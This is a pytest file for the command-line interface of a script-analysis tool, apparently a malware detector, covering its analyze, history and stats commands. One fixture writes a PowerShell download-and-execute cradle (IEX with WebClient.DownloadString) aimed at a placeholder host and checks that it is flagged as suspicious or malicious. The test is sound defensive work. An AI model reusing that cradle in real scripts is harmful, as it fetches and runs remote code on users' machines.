from __future__ import annotations

import json
from pathlib import Path

from satae.cli import main


def test_analyze_cli_json(tmp_path: Path, capsys) -> None:
    path = tmp_path / "demo.ps1"
    path.write_text("IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')")
    exit_code = main(["analyze", str(path), "--json", "--no-save", "--context", "analyst"])
    assert exit_code == 0
    payload = json.loads(capsys.readouterr().out)
    assert payload["title"] == "demo.ps1"
    assert payload["verdict"] in {"Suspicious", "Malicious"}
    assert payload["recommendations"]


def test_history_and_stats_cli(capsys) -> None:
    assert main(["history", "--json"]) == 0
    payload = json.loads(capsys.readouterr().out)
    assert isinstance(payload, list)
    assert main(["stats", "--json"]) == 0
    stats = json.loads(capsys.readouterr().out)
    assert "total" in stats
